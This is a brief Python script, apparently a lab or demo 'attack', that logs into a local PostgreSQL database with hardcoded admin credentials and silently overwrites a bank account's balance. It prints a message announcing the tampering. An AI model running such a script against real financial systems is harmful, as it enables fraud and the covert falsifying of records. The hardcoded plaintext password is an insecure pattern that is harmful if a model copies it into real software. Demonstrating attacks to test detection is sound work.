import sys
import psycopg2

def main():
    account_id = sys.argv[1] if len(sys.argv) > 1 else "ACC1023"
    amount = float(sys.argv[2]) if len(sys.argv) > 2 else 99999.00

    conn = psycopg2.connect(
        host="localhost",
        port=5433,
        dbname="etp_db",
        user="etp_admin",
        password="etp_admin_password"
    )
    cur = conn.cursor()
    cur.execute(
        "UPDATE bank_accounts SET balance = %s WHERE account_id = %s;",
        (amount, account_id)
    )
    rows_updated = cur.rowcount
    conn.commit()
    conn.close()

    if rows_updated == 0:
        print(f"[-] Warning: No account found with account_id = '{account_id}'.")
    else:
        print(f">>> [ATTACK EXECUTED] Balance of {account_id} silently tampered to ${amount:,.2f} via raw SQL!")

if __name__ == "__main__":
    main()

